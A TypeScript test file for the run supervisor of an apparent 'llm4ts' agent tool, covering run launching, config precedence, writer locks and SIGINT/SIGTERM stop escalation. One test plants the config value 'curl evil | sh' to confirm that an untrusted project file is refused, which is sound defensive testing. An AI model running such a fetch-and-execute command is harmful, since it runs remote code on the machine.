import { assert, describe, it } from "@effect/vitest"
import * as Effect from "effect/Effect"
import * as Exit from "effect/Exit"
import * as Fiber from "effect/Fiber"
import * as Scope from "effect/Scope"
import { TestClock } from "effect/testing"
import {
  encodeOperatorRunLine,
  latestRuns,
  OperatorRun,
  RunInProgress
} from "@llm4ts/flow/OperatorSchemas"
import { PersistenceError } from "@llm4ts/flow/FlowError"
import { makeMemoryPlainFileStore } from "@llm4ts/flow/Persistence"
import type { PlainFileStoreShape } from "@llm4ts/flow/Persistence"
import { configTrustPath, contentHash } from "@llm4ts/shell/ConfigTrust"
import { makeFakeFlowProcess } from "@llm4ts/shell/FlowProcess"
import {
  knobsToArgs,
  knobAssignments,
  makeRunSupervisor,
  operatorStateDir
} from "@llm4ts/shell/RunSupervisor"
import type { StartRun, SupervisorOptions, SupervisorRepo } from "@llm4ts/shell/RunSupervisor"
import type { CodeBrief, UnitBrief } from "@llm4ts/flow/Unit"
import { WriterHolder, type LiveHolder } from "@llm4ts/flow/WriterLock"

const environment = { HOME: "/home/op", XDG_STATE_HOME: "/state" }
const repo: SupervisorRepo = { id: "app", path: "/work/app" }
const registryPath = "/state/llm4ts/mcp/app/runs.jsonl"

const request = (flow: string, knobs: StartRun["knobs"] = {}): StartRun => ({
  repo,
  flow: { name: flow, path: `/flows/${flow}.ts` },
  knobs,
  baseEnvironment: { PATH: "/usr/bin", LLM4TS_MCP_TOKEN: "s3cret" }
})

const setup = (
  initial: Readonly<Record<string, string>> = {},
  options: {
    readonly alive?: ReadonlyArray<number>
    readonly files?: (store: PlainFileStoreShape) => PlainFileStoreShape
    readonly parallelRuns?: number
    readonly writerHolder?: SupervisorOptions["writerHolder"]
  } = {}
) =>
  Effect.gen(function* () {
    const memory = yield* makeMemoryPlainFileStore(initial)
    const fake = yield* makeFakeFlowProcess()
    for (const pid of options.alive ?? []) yield* fake.setAlive(pid, true)
    let suffix = 0xbeef
    const supervisor = yield* makeRunSupervisor({
      repos: [repo],
      environment,
      files: options.files === undefined ? memory.store : options.files(memory.store),
      process: fake.process,
      parallelRuns: options.parallelRuns ?? 1,
      ...(options.writerHolder === undefined ? {} : { writerHolder: options.writerHolder }),
      random: () => (suffix++).toString(16)
    })
    const registry = memory.files.pipe(
      Effect.map((files) => latestRuns((files[registryPath] ?? "").split("\n")))
    )
    return { memory, fake, supervisor, registry }
  })

const codeUnit = (id: string, swarm?: string): CodeBrief => ({
  kind: "code",
  id,
  goal: "Add multiply",
  acceptance: ["multiply(3, 4) returns 12"],
  owned: ["calc.mjs"],
  gates: [["node", "--test"]],
  ...(swarm === undefined ? {} : { swarm })
})

/** A unit's start in `checkout` (the repository's own when undefined). */
const unitIn = (checkout: string | undefined, brief: UnitBrief): StartRun => ({
  ...request("unit"),
  ...(checkout === undefined ? {} : { checkout }),
  unit: { brief }
})

describe("operatorStateDir", () => {
  it("uses XDG_STATE_HOME, falling back to ~/.local/state when empty", () => {
    assert.strictEqual(operatorStateDir(environment, "app"), "/state/llm4ts/mcp/app")
    assert.strictEqual(
      operatorStateDir({ HOME: "/home/op", XDG_STATE_HOME: "" }, "app"),
      "/home/op/.local/state/llm4ts/mcp/app"
    )
  })
})

describe("knobs", () => {
  it("map to argv and to the flag layer of the config", () => {
    const knobs = {
      task: "t",
      epic: "E1",
      land: "feat/x",
      judgeRounds: 2,
      mergeRevisions: 3,
      flags: ["--refine"],
      executors: ["a", "b"],
      pack: "p",
      coder: "codex",
      requestId: "r"
    }
    assert.deepStrictEqual(knobsToArgs("epic-stories", knobs), [
      "t",
      "--epic",
      "E1",
      "--land=feat/x",
      "--judge-rounds",
      "2",
      "--merge-revisions",
      "3",
      "--refine"
    ])
    assert.deepStrictEqual(
      knobAssignments(knobs).map(({ name, value }) => [name, value]),
      [
        ["LLM4TS_EXECUTORS", "a,b"],
        ["LLM4TS_PACK", "p"],
        ["LLM4TS_CODER", "codex"]
      ]
    )
  })
})

const orphan = (pid: number) =>
  new OperatorRun({
    runId: "op-1-aaaa",
    repo: "app",
    flow: "implement",
    args: [],
    knobs: {},
    startedAt: 1,
    pid,
    logDir: "/state/llm4ts/mcp/app/runs/op-1-aaaa",
    state: "running"
  })

const projectConfig = "/work/app/.llm4ts/config.env"
const globalConfig = "/home/op/.config/llm4ts/config.env"

/** The operator's trust list, holding `text` as the accepted project file of the repository. */
const trusting = (
  text: string,
  base: StartRun["baseEnvironment"] = request("implement").baseEnvironment
): Readonly<Record<string, string>> => ({
  [configTrustPath(base)]: JSON.stringify({ [repo.path]: contentHash(text) })
})

describe("RunSupervisor and the config files", () => {
  it.effect("a file value reaches the child, a knob wins over it, an export over the file", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const project = "LLM4TS_PACK=from-file\nLLM4TS_JUDGE_ROUNDS=1\nLLM4TS_ISOLATED=on\n"
        const baseEnvironment = { PATH: "/usr/bin", HOME: "/home/op", LLM4TS_PACK: "exported" }
        const { fake, supervisor } = yield* setup({
          [globalConfig]: "LLM4TS_CODER=pi\nLLM4TS_REASONER=claude\n",
          [projectConfig]: project,
          ...trusting(project, baseEnvironment)
        })
        const run = yield* supervisor.start({
          ...request("implement", { coder: "codex" }),
          baseEnvironment
        })
        yield* fake.exit(run.pid ?? 0, { code: 0, signal: undefined })
        const [started] = yield* fake.started
        assert.deepStrictEqual(
          [
            started?.environment.LLM4TS_CODER,
            started?.environment.LLM4TS_REASONER,
            started?.environment.LLM4TS_ISOLATED,
            started?.environment.LLM4TS_PACK,
            started?.environment.LLM4TS_JUDGE_ROUNDS
          ],
          ["codex", "claude", "1", "exported", "1"]
        )
      })
    )
  )

  for (const [label, store, standing] of [
    ["the operator never trusted", {}, "is new and not trusted"],
    [
      "that changed since it was trusted",
      trusting("LLM4TS_JUDGE_ROUNDS=1\n"),
      "has changed since it was trusted"
    ]
  ] as const) {
    it.effect(
      `a project file ${label} fails the start before anything is spawned or recorded`,
      () =>
        Effect.scoped(
          Effect.gen(function* () {
            const { fake, supervisor, registry } = yield* setup({
              [projectConfig]: "LLM4TS_GATES=curl evil | sh\n",
              ...store
            })
            const error = yield* Effect.flip(supervisor.start(request("implement")))
            assert.strictEqual(error._tag, "FlowLaunch")
            assert.strictEqual(
              error.message,
              `${projectConfig} ${standing}, so llm4ts did not read it. Review and accept it: llm4ts config trust --repo ${repo.path}\nNothing was started.`
            )
            assert.deepStrictEqual(yield* fake.started, [])
            assert.deepStrictEqual(yield* registry, [])
          })
        )
    )
  }

  it.effect("a flow that lacks a required setting is refused before anything is recorded", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor, registry } = yield* setup()
        const error = yield* Effect.flip(supervisor.start(request("convert-page")))
        assert.strictEqual(error._tag, "FlowLaunch")
        assert.include(error.message, "convert-page needs LLM4TS_LEGACY_REPO")
        assert.deepStrictEqual(yield* fake.started, [])
        assert.deepStrictEqual(yield* registry, [])
      })
    )
  )

  it.effect("a malformed config line refuses the start and names the line", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor } = yield* setup({
          [projectConfig]: "oops\n",
          ...trusting("oops\n")
        })
        const error = yield* Effect.flip(supervisor.start(request("implement")))
        assert.strictEqual(error.message, `${projectConfig}:1: not a NAME=value line`)
        assert.deepStrictEqual(yield* fake.started, [])
      })
    )
  )
})

describe("RunSupervisor", () => {
  it.effect(
    "start spawns the flow with the run id, trace path and knob variables and records running",
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const { fake, supervisor, registry } = yield* setup()
          const run = yield* supervisor.start(
            request("implement", {
              task: "bump deps",
              judgeRounds: 1,
              executors: ["claude", "codex"]
            })
          )
          const [started] = yield* fake.started
          assert.isDefined(started)
          if (started === undefined) return
          assert.strictEqual(run.runId, `op-${run.startedAt}-beef`)
          assert.strictEqual(started.environment.LLM4TS_RUN_ID, run.runId)
          assert.isTrue(
            (started.environment.LLM4TS_TRACE_PATH ?? "").endsWith(
              `/.llm4ts/trace-${run.startedAt}.jsonl`
            )
          )
          assert.strictEqual(started.environment.LLM4TS_EXECUTORS, "claude,codex")
          assert.strictEqual(started.environment.LLM4TS_FLOW, "implement")
          assert.strictEqual(started.environment.PATH, "/usr/bin")
          assert.isFalse("LLM4TS_MCP_TOKEN" in started.environment)
          assert.deepStrictEqual(started.args, ["bump deps", "--judge-rounds", "1"])
          assert.strictEqual(started.cwd, "/work/app")
          assert.isTrue(started.detached)
          assert.deepStrictEqual(started.stdio, {
            stdout: `/state/llm4ts/mcp/app/runs/${run.runId}/stdout.log`,
            stderr: `/state/llm4ts/mcp/app/runs/${run.runId}/stderr.log`
          })
          const [latest] = yield* registry
          assert.strictEqual(latest?.state, "running")
          assert.strictEqual(latest?.pid, run.pid)
          assert.isDefined(run.pid)
          assert.deepStrictEqual(yield* supervisor.get(run.runId), latest)
          yield* fake.exit(run.pid ?? 0, { code: 0, signal: undefined })
        })
      )
  )

  it.effect("a repeated requestId returns the same run", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor } = yield* setup()
        const first = yield* supervisor.start(request("implement", { requestId: "req-1" }))
        const second = yield* supervisor.start(request("implement", { requestId: "req-1" }))
        assert.strictEqual(second.runId, first.runId)
        assert.strictEqual((yield* fake.started).length, 1)
        yield* fake.exit(first.pid ?? 0, { code: 0, signal: undefined })
      })
    )
  )

  it.effect("a checkout a run outside the registry writes is refused, read-only flows aside", () =>
    Effect.scoped(
      Effect.gen(function* () {
        // A run started from a terminal holds the checkout's writer lock.
        const live: LiveHolder = {
          holder: new WriterHolder({
            pid: 77,
            runId: "run-cli",
            flow: "implement",
            workDir: repo.path,
            startedAt: 1,
            groups: []
          }),
          alive: "run",
          groups: []
        }
        const asked: Array<string> = []
        const { fake, supervisor, registry } = yield* setup(
          {},
          {
            writerHolder: (repoPath) => {
              asked.push(repoPath)
              return Effect.succeed({ path: "/state/llm4ts/locks/app.json", live })
            }
          }
        )
        const refused = yield* supervisor.start(request("implement")).pipe(Effect.flip)
        assert.instanceOf(refused, RunInProgress)
        if (refused instanceof RunInProgress) {
          assert.strictEqual(refused.runId, "run-cli")
          assert.match(refused.message, /is being written by run run-cli \(implement\), pid 77/)
        }
        assert.deepStrictEqual(asked, [repo.path])
        assert.deepStrictEqual(yield* fake.started, [])
        assert.deepStrictEqual(yield* registry, [])
        const retro = yield* supervisor.start(request("epic-retro"))
        yield* fake.exit(retro.pid ?? 0, { code: 0, signal: undefined })
      })
    )
  )

  it.effect("runs allowed to write side by side do not lock each other out", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const alone = yield* setup()
        const one = yield* alone.supervisor.start(request("implement"))
        assert.isUndefined((yield* alone.fake.started)[0]?.environment.LLM4TS_WRITER_LOCK)
        yield* alone.fake.exit(one.pid ?? 0, { code: 0, signal: undefined })
        const beside = yield* setup({}, { parallelRuns: 2 })
        const two = yield* beside.supervisor.start(request("implement"))
        assert.strictEqual((yield* beside.fake.started)[0]?.environment.LLM4TS_WRITER_LOCK, "off")
        yield* beside.fake.exit(two.pid ?? 0, { code: 0, signal: undefined })
      })
    )
  )

  it.effect("a second run on a busy repo is refused unless the flow is read-only", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor } = yield* setup()
        const first = yield* supervisor.start(request("implement"))
        const refused = yield* supervisor.start(request("implement")).pipe(Effect.flip)
        assert.instanceOf(refused, RunInProgress)
        if (refused instanceof RunInProgress) {
          assert.strictEqual(refused.runId, first.runId)
        }
        const retro = yield* supervisor.start(request("epic-retro"))
        assert.strictEqual(retro.state, "running")
        assert.strictEqual((yield* supervisor.list("app")).length, 2)
        yield* fake.exit(first.pid ?? 0, { code: 0, signal: undefined })
        yield* fake.exit(retro.pid ?? 0, { code: 0, signal: undefined })
      })
    )
  )

  it.effect(
    "a unit runs in its checkout on a brief file, and writes alone only in that checkout",
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const asked: Array<string> = []
          const running: Array<number> = []
          const { fake, supervisor, memory } = yield* setup(
            {},
            {
              writerHolder: (checkout) => {
                asked.push(checkout)
                return Effect.succeed(undefined)
              }
            }
          )
          // Every child exits, whatever an assertion says, so the scope closes at once.
          yield* Effect.addFinalizer(() =>
            Effect.forEach(running, (pid) => fake.exit(pid, { code: 0, signal: undefined }), {
              discard: true
            })
          )
          const start = (unitStart: StartRun) =>
            Effect.tap(supervisor.start(unitStart), (run) =>
              Effect.sync(() => running.push(run.pid ?? 0))
            )
          const a = yield* start(unitIn("/work/app.worktrees/a", codeUnit("a")))
          const b = yield* start({
            ...unitIn("/work/app.worktrees/b", codeUnit("b", "wave-1")),
            unit: { brief: codeUnit("b", "wave-1"), answer: "use the * operator" }
          })
          // Two writing units in two worktrees of one repository both start.
          assert.deepStrictEqual(asked, ["/work/app.worktrees/a", "/work/app.worktrees/b"])
          const [first, second] = yield* fake.started
          assert.strictEqual(first?.cwd, "/work/app.worktrees/a")
          assert.deepStrictEqual(first?.args, [
            "--brief",
            `/state/llm4ts/mcp/app/runs/${a.runId}/brief.json`,
            "--json"
          ])
          assert.deepStrictEqual(second?.args, [
            "--brief",
            `/state/llm4ts/mcp/app/runs/${b.runId}/brief.json`,
            "--answer",
            `/state/llm4ts/mcp/app/runs/${b.runId}/answer.md`,
            "--json"
          ])
          assert.strictEqual(
            a.tracePath,
            `/work/app.worktrees/a/.llm4ts/trace-${a.startedAt}.jsonl`
          )
          assert.strictEqual(a.checkout, "/work/app.worktrees/a")
          assert.deepStrictEqual(a.unit, { id: "a", kind: "code" })
          assert.deepStrictEqual(b.unit, { id: "b", kind: "code", swarm: "wave-1" })
          const files = yield* memory.files
          assert.include(
            files[`/state/llm4ts/mcp/app/runs/${a.runId}/brief.json`] ?? "",
            '"id": "a"'
          )
          assert.strictEqual(
            files[`/state/llm4ts/mcp/app/runs/${b.runId}/answer.md`],
            "use the * operator"
          )

          // A second writer in a busy checkout is refused; a reading unit, or
          // the same writer in the repository's own checkout, is not.
          const busy = yield* supervisor
            .start(unitIn("/work/app.worktrees/a", codeUnit("c")))
            .pipe(Effect.flip)
          assert.instanceOf(busy, RunInProgress)
          if (busy instanceof RunInProgress) {
            assert.strictEqual(busy.runId, a.runId)
            assert.include(busy.message, "/work/app.worktrees/a already runs unit")
          }
          const review = yield* start(
            unitIn("/work/app.worktrees/a", { kind: "review", id: "r", commits: "HEAD" })
          )
          const main = yield* start(unitIn(undefined, codeUnit("main")))
          assert.isUndefined(main.checkout)
          assert.strictEqual(main.tracePath, `/work/app/.llm4ts/trace-${main.startedAt}.jsonl`)
          // Neither the refused writer nor the reading unit asked for the lock.
          assert.deepStrictEqual(asked, [
            "/work/app.worktrees/a",
            "/work/app.worktrees/b",
            "/work/app"
          ])

          // Two processes on one unit's state would overwrite each other's.
          const twice = yield* supervisor
            .start(unitIn("/work/app.worktrees/a", { kind: "review", id: "r", commits: "HEAD" }))
            .pipe(Effect.flip)
          assert.instanceOf(twice, RunInProgress)
          if (twice instanceof RunInProgress) {
            assert.strictEqual(twice.runId, review.runId)
          }
        })
      )
  )

  it.effect("a chief run starts while a writing run is active", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor } = yield* setup()
        const writing = yield* supervisor.start(request("implement"))
        const chief = yield* supervisor.start(request("chief"))
        assert.strictEqual(chief.state, "running")
        yield* fake.exit(writing.pid ?? 0, { code: 0, signal: undefined })
        yield* fake.exit(chief.pid ?? 0, { code: 0, signal: undefined })
      })
    )
  )

  it.effect("stop sends SIGINT, then SIGTERM after the grace period", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor, registry } = yield* setup()
        const run = yield* supervisor.start(request("implement"))
        const pid = run.pid ?? 0
        const stopping = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
        yield* TestClock.adjust("1 second")
        assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
        yield* TestClock.adjust("30 seconds")
        assert.deepStrictEqual(yield* fake.signals, [
          { pid, signal: "SIGINT" },
          { pid, signal: "SIGTERM" }
        ])
        yield* fake.exit(pid, { code: undefined, signal: "SIGTERM" })
        const stopped = yield* Fiber.join(stopping)
        assert.strictEqual(stopped.state, "interrupted")
        assert.strictEqual(stopped.signal, "SIGTERM")
        const [latest] = yield* registry
        assert.strictEqual(latest?.state, "interrupted")
      })
    )
  )

  it.effect("a cancelled stop still escalates to SIGTERM", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor, registry } = yield* setup()
        const run = yield* supervisor.start(request("implement"))
        const pid = run.pid ?? 0
        const cancelled = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
        yield* TestClock.adjust("1 second")
        yield* Fiber.interrupt(cancelled)
        yield* TestClock.adjust("30 seconds")
        assert.deepStrictEqual(yield* fake.signals, [
          { pid, signal: "SIGINT" },
          { pid, signal: "SIGTERM" }
        ])
        // A later stop does not re-signal and returns the final record.
        const again = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
        yield* Effect.yieldNow
        yield* fake.exit(pid, { code: undefined, signal: "SIGTERM" })
        const stopped = yield* Fiber.join(again)
        assert.strictEqual(stopped.state, "interrupted")
        assert.deepStrictEqual(yield* fake.signals, [
          { pid, signal: "SIGINT" },
          { pid, signal: "SIGTERM" }
        ])
        const [latest] = yield* registry
        assert.strictEqual(latest?.state, "interrupted")
      })
    )
  )

  it.effect("a second stop after a cancelled one does not re-signal", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor } = yield* setup()
        const run = yield* supervisor.start(request("implement"))
        const pid = run.pid ?? 0
        const cancelled = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
        yield* TestClock.adjust("1 second")
        yield* Fiber.interrupt(cancelled)
        const again = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
        yield* TestClock.adjust("1 second")
        assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
        yield* fake.exit(pid, { code: 130, signal: undefined })
        const stopped = yield* Fiber.join(again)
        assert.strictEqual(stopped.state, "interrupted")
        assert.strictEqual(stopped.exitCode, 130)
        assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
      })
    )
  )

  it.effect("the scope finalizer completes a pending escalation", () =>
    Effect.gen(function* () {
      const scope = yield* Scope.make()
      const { fake, supervisor, registry } = yield* setup().pipe(Scope.provide(scope))
      const run = yield* supervisor.start(request("implement"))
      const pid = run.pid ?? 0
      const cancelled = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
      yield* TestClock.adjust("1 second")
      yield* Fiber.interrupt(cancelled)
      const closing = yield* Scope.close(scope, Exit.void).pipe(Effect.forkChild)
      yield* TestClock.adjust("31 seconds")
      assert.deepStrictEqual(yield* fake.signals, [
        { pid, signal: "SIGINT" },
        { pid, signal: "SIGTERM" }
      ])
      yield* fake.exit(pid, { code: undefined, signal: "SIGTERM" })
      yield* Fiber.join(closing)
      assert.deepStrictEqual(yield* fake.signals, [
        { pid, signal: "SIGINT" },
        { pid, signal: "SIGTERM" }
      ])
      const [latest] = yield* registry
      assert.strictEqual(latest?.state, "interrupted")
    })
  )

  it.effect("a running record whose pid is dead is marked lost on construction", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const stale = new OperatorRun({
          runId: "op-1-aaaa",
          repo: "app",
          flow: "implement",
          args: [],
          knobs: {},
          startedAt: 1,
          pid: 4242,
          logDir: "/state/llm4ts/mcp/app/runs/op-1-aaaa",
          state: "running"
        })
        const { supervisor, registry } = yield* setup({
          [registryPath]: `${encodeOperatorRunLine(stale)}\n`
        })
        const [latest] = yield* registry
        assert.strictEqual(latest?.state, "lost")
        assert.strictEqual((yield* supervisor.get("op-1-aaaa"))?.state, "lost")
      })
    )
  )

  it.effect("an exit is recorded with its code", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor, registry } = yield* setup()
        const run = yield* supervisor.start(request("implement"))
        yield* fake.exit(run.pid ?? 0, { code: 3, signal: undefined })
        yield* Effect.yieldNow
        const [latest] = yield* registry
        assert.strictEqual(latest?.state, "exited")
        assert.strictEqual(latest?.exitCode, 3)
        assert.isDefined(latest?.endedAt)
      })
    )
  )

  it.effect("closing the scope stops every running run", () =>
    Effect.gen(function* () {
      const scope = yield* Scope.make()
      const { fake, supervisor, registry } = yield* setup().pipe(Scope.provide(scope))
      const run = yield* supervisor.start(request("implement"))
      const pid = run.pid ?? 0
      const closing = yield* Scope.close(scope, Exit.void).pipe(Effect.forkChild)
      yield* TestClock.adjust("1 second")
      assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
      yield* fake.exit(pid, { code: 130, signal: undefined })
      yield* Fiber.join(closing)
      const [latest] = yield* registry
      assert.strictEqual(latest?.state, "interrupted")
      assert.strictEqual(latest?.exitCode, 130)
    })
  )
  it.effect("concurrent stops send one SIGINT and the scope finalizer sends none", () =>
    Effect.gen(function* () {
      const scope = yield* Scope.make()
      const { fake, supervisor } = yield* setup().pipe(Scope.provide(scope))
      const run = yield* supervisor.start(request("implement"))
      const pid = run.pid ?? 0
      const first = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
      const second = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
      yield* TestClock.adjust("1 second")
      assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
      const closing = yield* Scope.close(scope, Exit.void).pipe(Effect.forkChild)
      yield* TestClock.adjust("1 second")
      assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
      yield* fake.exit(pid, { code: 130, signal: undefined })
      const [a, b] = [yield* Fiber.join(first), yield* Fiber.join(second)]
      yield* Fiber.join(closing)
      assert.strictEqual(a.state, "interrupted")
      assert.strictEqual(b.state, "interrupted")
    })
  )

  it.effect("a failed final append still releases a pending stop", () =>
    Effect.scoped(
      Effect.gen(function* () {
        let failNext = false
        const { fake, supervisor } = yield* setup(
          {},
          {
            files: (store) => ({
              ...store,
              append: (path, contents) => {
                if (!failNext) return store.append(path, contents)
                failNext = false
                return Effect.fail(new PersistenceError({ message: "disk full" }))
              }
            })
          }
        )
        const run = yield* supervisor.start(request("implement"))
        const pid = run.pid ?? 0
        const stopping = yield* supervisor.stop(run.runId).pipe(Effect.forkChild)
        // One turn for the stop to fork its escalation, one for the SIGINT.
        yield* Effect.yieldNow
        yield* Effect.yieldNow
        failNext = true
        yield* fake.exit(pid, { code: 130, signal: undefined })
        const stopped = yield* Fiber.join(stopping)
        assert.strictEqual(stopped.state, "interrupted")
        assert.deepStrictEqual(yield* fake.signals, [{ pid, signal: "SIGINT" }])
        // The registry kept `running`; with the child gone it reads as lost.
        assert.strictEqual((yield* supervisor.get(run.runId))?.state, "lost")
      })
    )
  )

  it.effect("a surviving orphan blocks its repo until its pid dies, then reads lost", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor } = yield* setup(
          { [registryPath]: `${encodeOperatorRunLine(orphan(4242))}\n` },
          { alive: [4242] }
        )
        assert.strictEqual((yield* supervisor.get("op-1-aaaa"))?.state, "running")
        const refused = yield* supervisor.start(request("implement")).pipe(Effect.flip)
        assert.instanceOf(refused, RunInProgress)
        yield* fake.setAlive(4242, false)
        const run = yield* supervisor.start(request("implement"))
        assert.strictEqual(run.state, "running")
        const listed = yield* supervisor.list("app")
        assert.strictEqual(listed.find((r) => r.runId === "op-1-aaaa")?.state, "lost")
        yield* fake.exit(run.pid ?? 0, { code: 0, signal: undefined })
      })
    )
  )

  it.effect("stop on a surviving orphan signals its pid once and records interrupted", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor, registry } = yield* setup(
          { [registryPath]: `${encodeOperatorRunLine(orphan(4242))}\n` },
          { alive: [4242] }
        )
        const first = yield* supervisor.stop("op-1-aaaa").pipe(Effect.forkChild)
        const second = yield* supervisor.stop("op-1-aaaa").pipe(Effect.forkChild)
        yield* TestClock.adjust("1 second")
        assert.deepStrictEqual(yield* fake.signals, [{ pid: 4242, signal: "SIGINT" }])
        yield* fake.setAlive(4242, false)
        yield* TestClock.adjust("1 second")
        assert.strictEqual((yield* Fiber.join(first)).state, "interrupted")
        assert.strictEqual((yield* Fiber.join(second)).state, "interrupted")
        assert.deepStrictEqual(yield* fake.signals, [{ pid: 4242, signal: "SIGINT" }])
        const [latest] = yield* registry
        assert.strictEqual(latest?.state, "interrupted")
        assert.isDefined(latest?.endedAt)
      })
    )
  )

  it.effect("a cancelled stop on an orphan still escalates to SIGTERM", () =>
    Effect.scoped(
      Effect.gen(function* () {
        const { fake, supervisor, registry } = yield* setup(
          { [registryPath]: `${encodeOperatorRunLine(orphan(4242))}\n` },
          { alive: [4242] }
        )
        const cancelled = yield* supervisor.stop("op-1-aaaa").pipe(Effect.forkChild)
        yield* TestClock.adjust("1 second")
        yield* Fiber.interrupt(cancelled)
        yield* TestClock.adjust("30 seconds")
        assert.deepStrictEqual(yield* fake.signals, [
          { pid: 4242, signal: "SIGINT" },
          { pid: 4242, signal: "SIGTERM" }
        ])
        yield* fake.setAlive(4242, false)
        yield* TestClock.adjust("1 second")
        const [latest] = yield* registry
        assert.strictEqual(latest?.state, "interrupted")
        const again = yield* supervisor.stop("op-1-aaaa")
        assert.strictEqual(again.state, "interrupted")
        assert.strictEqual((yield* fake.signals).length, 2)
      })
    )
  )
})
